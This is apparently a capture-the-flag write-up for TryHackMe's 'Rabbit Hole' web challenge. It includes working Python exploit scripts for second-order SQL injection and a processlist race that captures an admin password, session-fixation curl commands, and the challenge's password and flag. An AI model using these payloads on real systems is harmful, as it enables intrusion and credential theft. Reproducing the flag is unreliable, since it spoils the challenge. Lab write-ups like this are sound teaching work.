---
tags:
  - CTF
  - TryHackMe
  - writeup
  - mysql
  - processlist
  - second-order-sqli
  - session-fixation
  - sqli
  - web
  - sql-injection
difficulty: Easy (marked) / Medium (actual)
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{this_is_the_way_step_inside_jNu8uJ9tvKfH1n48}
---

# Rabbit Hole — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **IP:** 10.65.179.124
- **Difficulty:** Easy (marked) / Medium (actual)
- **Category:** Web / SQL Injection / Session Fixation
- **Flag:** `THM{this_is_the_way_step_inside_jNu8uJ9tvKfH1n48}`

---

## Summary

A web app with a login page that screams SQL injection -- but the blind SQLi on login is a deliberate rabbit hole. The real vulnerability is a second-order SQL injection on the index page using a double-quote string delimiter, weaponized to read from `information_schema.processlist` and catch the admin bot's live login query -- including the plaintext password passed to `md5()`. That password doubles as the SSH credential, which also has unrestricted sudo.

---

## Enumeration

### Port Scan

```
22/tcp  open  ssh     OpenSSH 8.9p1
80/tcp  open  http    Apache httpd 2.4.59 (Debian)
```

### Web App Surface

```
/register.php  — register a new account
/login.php     — login, 5-second anti-bruteforce delay on every request
/index.php     — authenticated; last 5 login timestamps for admin + current user
/logout.php    — session termination
```

Key observations from initial enumeration:
- Login page says: *"anti-bruteforce measures in place, implemented with database queries"* -- a direct hint at SQL involvement
- Session cookie (`PHPSESSID`) does **not** have the HttpOnly flag set
- An admin bot logs in every minute (visible from recurring timestamps in the admin table)
- Every login request takes exactly 5 seconds regardless of credentials

---

## The Rabbit Hole

The login page is injectable via the username field:

```
username=admin' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='T'-- -
```

This looks like a working boolean blind SQLi oracle -- login returns 302 on true, 200 on false. **It doesn't work**, for two reasons:

1. The password check is done in **PHP**, not SQL -- commenting out `AND password=...` has no effect on authentication
2. The 5-second delay on every request is SQL-level (`UNION ALL SELECT null,null,null,SLEEP(5)` appended to every login query), making time-based extraction indistinguishable from the baseline

`X-Forwarded-For` bypasses the IP-based rate limit, but the login oracle still doesn't work because the PHP-level password check is unaffected.

> [!warning] This Is The Rabbit Hole
> The challenge is deliberately designed to make you spend time on login SQLi. The name is a meta-hint. If you're staring at the login page for more than 20 minutes, step back and look at what happens after login.

---

## Rabbit Holes Catalogued

| Approach | Why It Failed |
|----------|---------------|
| Boolean blind SQLi on login | PHP does password check, not SQL -- login never succeeds via injection |
| Time-based blind SQLi | 5-second baseline delay makes SLEEP() indistinguishable |
| Second-order UNION via single-quote username | Session stores user_id (integer) -- index.php queries are parameterized |
| UNION auth bypass (fake row) | PHP uses hashed password comparison -- can't fake the hash |
| XSS via username | Admin bot is not a real browser (no JS execution) |
| Error-based SQLi | Errors suppressed, nothing shown |
| MD5 hash cracking | 32-char hash not in rockyou or common CTF wordlists |
| PHP magic hash (0e type juggling) | Hash starts with 0e but login check is strict comparison |

---

## Session Fixation (Bonus Path Discovered)

The PHPSESSID cookie has no HttpOnly flag and the server accepts client-supplied session IDs:

```bash
# Set a known session ID before admin logs in
curl -sk http://10.65.179.124/login.php \
  -H "Cookie: PHPSESSID=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" -I

# Log in with that session ID
curl -sk -X POST http://10.65.179.124/login.php \
  -H "Cookie: PHPSESSID=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" \
  -d "username=larry2&password=pass123&login=login"

# Wait ~60s for admin bot, then check session
sleep 65
curl -sk http://10.65.179.124/ \
  -H "Cookie: PHPSESSID=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

Admin's bot logged into our fixated session, giving us an authenticated admin session. However the index page content is identical for all users -- the flag is not exposed this way. Session fixation confirms admin is a bot and the session is not regenerated on login.

---

## Real Vulnerability -- Second-Order SQLi (Double-Quote Delimiter)

### Discovery

Usernames are stored unescaped and reflected in the index page header:

```html
<thead><th>User 42 - [username here] last logins</th></thead>
```

The login-history query on `index.php` uses **double quotes** as the string delimiter:

```sql
SELECT x, login_time FROM logins WHERE username="[session_username]"
```

Single-quote injections store literally in the DB without breaking out. A **double-quote** in the username does break out:

```
username = abc" UNION SELECT 1,2-- -
```

Results in:

```sql
SELECT x, login_time FROM logins WHERE username="abc" UNION SELECT 1,2-- -"
```

> [!important] Second-Order SQLi Location
> The injection point is NOT the login form -- it is the index page query that uses the stored username. Register a malicious username, log in, and the payload fires when index.php renders your login history.

### Exploitation Script

```python
import requests, re, random

base = "http://10.65.179.124"

def get_data(sql):
    prefix = f"zv{random.randint(10000,99999)}"
    s = requests.Session()
    uname = f'{prefix}" UNION SELECT 1,({sql})-- -'
    s.post(f"{base}/register.php",
           data={"username": uname, "password": "test", "submit": "submit"})
    s.post(f"{base}/login.php",
           data={"username": uname, "password": "test", "login": "login"})
    r = s.get(f"{base}/")
    tds = re.findall(r'<tr><td>(.*?)</td></tr>', r.text)
    for td in tds:
        if not re.match(r'\d{4}-\d{2}-\d{2}', td):
            return td
    return ""
```

### Database Enumeration

```python
# Tables
get_data('SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()')
# → users, logins

# Columns in users
get_data('SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name="users"')
# → id, username, password

# Admin password hash (MD5, 32 chars -- display truncates to 16)
get_data('SELECT password FROM users WHERE username="admin"')
# → 0e3ab8e45ac1163c  (truncated)

# Full hash via chunked hex extraction
# → 0e3ab8e45ac1163c2343990e427c66ff (MD5, not in rockyou)
```

> [!note] Output Truncation
> The `login_time` column has a ~16 character display limit. Long values are silently truncated. Use `HEX(SUBSTRING(..., start, 4))` to extract data in 4-byte chunks, then decode from hex.

---

## Extracting the Flag -- Processlist Race

### The Key Insight

The admin bot logs in every minute. During login, the server executes:

```sql
SELECT * from users where (username='admin' and password=md5('PLAINTEXT_PASSWORD'))
UNION ALL SELECT null,null,null,SLEEP(5) LIMIT 1
```

The `SLEEP(5)` keeps this query alive in `information_schema.processlist` for **5 seconds** -- a window to extract the plaintext password being passed to `md5()`.

### The Attack

Register 11 sniffer users simultaneously, each reading a different 16-char chunk from the processlist:

```python
import requests, re, threading, time

base = "http://10.65.179.124"
results = {}

def register_sniffer(offset):
    tag = f"Q{offset}"
    payload = (f'{tag}" UNION SELECT 1,mid(info,{offset},16) '
               f'from information_schema.processlist '
               f'where info not like \'%processlist%\' '
               f'and info not like \'%{tag}%\'-- -')
    s = requests.Session()
    s.post(f"{base}/register.php",
           data={"username": payload, "password": "test", "submit": "submit"})
    s.post(f"{base}/login.php",
           data={"username": payload, "password": "test", "login": "login"})
    # Poll until we get a non-timestamp result (admin query captured)
    for _ in range(30):
        r = s.get(f"{base}/")
        tds = re.findall(r'<tr><td>(.*?)</td></tr>', r.text)
        for td in tds:
            if not re.match(r'\d{4}-\d{2}-\d{2}', td):
                results[offset] = td
                return
        time.sleep(0.3)

threads = [threading.Thread(target=register_sniffer, args=(i,))
           for i in range(1, 180, 16)]
for t in threads: t.start()
for t in threads: t.join()

# Assemble
full = "".join(results.get(i, "?") for i in range(1, 180, 16))
print(full)
```

### Captured Chunks

| Offset | Captured |
|--------|----------|
| 1 | `SELECT * from us` |
| 17 | `ers where (usern` |
| 33 | `ame= 'admin' and` |
| 49 | ` password=md5('f` |
| 65 | `EeFBqOXBOLmjpTt0` |
| 81 | `B3LNpuwlr7mJxI9d` |
| 97 | `R8kgTpbOQcLlvgmo` |
| 113 | `Ct35qogicf8ao0Q'` |

**Extracted plaintext password:**

```
fEeFBqOXBOLmjpTt0B3LNpuwlr7mJxI9dR8kgTpbOQcLlvgmoCt35qogicf8ao0Q
```

---

## SSH Login → Flag

```bash
ssh admin@10.65.179.124
# Password: fEeFBqOXBOLmjpTt0B3LNpuwlr7mJxI9dR8kgTpbOQcLlvgmoCt35qogicf8ao0Q

sudo -l
# (ALL) ALL -- unrestricted sudo

cat ~/flag.txt
# THM{this_is_the_way_step_inside_jNu8uJ9tvKfH1n48}
```

---

## Key Lessons

> [!tip] Heed the Room Name
> "Rabbit Hole" is a direct meta-hint. When a room is named after a trap, the first obvious path IS the trap.

> [!tip] Double-Quote vs Single-Quote Delimiters
> Always test both when single-quote injections store literally without error or response change. MySQL supports both as string delimiters.

> [!tip] information_schema.processlist
> An underused exfiltration channel. Queries with artificial delays (SLEEP) stay alive in the processlist long enough to read their plaintext parameters -- including passwords passed to hashing functions.

> [!tip] Chunked Parallel Extraction
> When output is length-limited, run parallel sessions with staggered MID() offsets and poll simultaneously during the target window. Coordinate threads to hit the 5-second window.

> [!tip] Password Reuse
> Web app passwords commonly double as system credentials. Always try SSH after extracting any credential.

> [!tip] Session Fixation Check
> If PHPSESSID lacks HttpOnly and the server accepts client-supplied IDs, test session fixation. Even if it doesn't yield the flag directly, it confirms bot behavior and session handling.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SQL injection** — parameterized queries prevent injection. Always test input fields for SQLi.

## Tools Used

- `nmap`, `gobuster`, `curl`
- Python3 (`requests`, `re`, `threading`)
- Claude Code for parallel processlist extraction

---

## Tags

#ctf #thm #tryhackme #sqli #second-order-sqli #session-fixation #processlist #web #mysql

---

*TryHackMe — Rabbit Hole | Pwned*
